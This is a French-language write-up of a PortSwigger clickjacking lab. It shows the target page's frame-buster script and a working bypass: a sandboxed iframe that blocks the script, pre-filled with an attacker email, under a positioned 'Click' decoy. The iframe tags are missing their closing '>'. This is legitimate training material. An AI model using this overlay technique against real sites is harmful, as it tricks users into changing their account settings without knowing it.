---
icon: arrow-pointer
---

# Clickjacking avec script anti-frame

### Clickjacking with a frame buster script

{% embed url="https://portswigger.net/web-security/clickjacking/lab-frame-buster-script" %}

Réaliser une attaque de clickjacking qui modifie l’adresse e-mail de l’utilisateur malgré la présence d’un « frame buster ». Le labo est résolu lorsque l’e-mail du compte a été changé.

#### Identifiants fournis

* Utilisateur : `wiener`
* Mot de passe : `peter`

#### Constat initial

En essayant d’afficher la page du compte dans un `<iframe>` classique, la page renvoie le contenu suivant (exemple d’URL testé) :

{% code overflow="wrap" %}
```html
<iframe src="https://0a74006604f0c1e280f1038e00a10010.web-security-academy.net/my-account?email=wiener"</iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (368).png" alt=""><figcaption></figcaption></figure>

#### Protection observée (frame buster)

La page contient un script qui empêche d’être encadrée et remplace le corps du document si la page est chargée dans un cadre :

```javascript
if(top != self) {
 window.addEventListener("DOMContentLoaded", function() {
 document.body.innerHTML = 'This page cannot be framed';
 }, false);
}
```

Ce mécanisme détecte quand la page est dans un iframe et neutralise le contenu affiché.

{% code overflow="wrap" %}
```html
<iframe sandbox="allow-forms" src="https://0a74006604f0c1e280f1038e00a10010.web-security-academy.net/my-account?email=jordan@hacked.com"</iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (371).png" alt=""><figcaption></figcaption></figure>

Exemple de style et de calque de leurre utilisé

```javascript
<style>
iframe{
width: 500px;
height: 600px;
}
div{
position: relative;
top: 455px;
left: 80px;
}
</style>
<div>Click</div>
<iframe sandbox="allow-forms" src="https://0a74006604f0c1e280f1038e00a10010.web-security-academy.net/my-account?email=jordan@hacked.com"</iframe>
```

<figure><img src="../../.gitbook/assets/image (372).png" alt=""><figcaption></figcaption></figure>
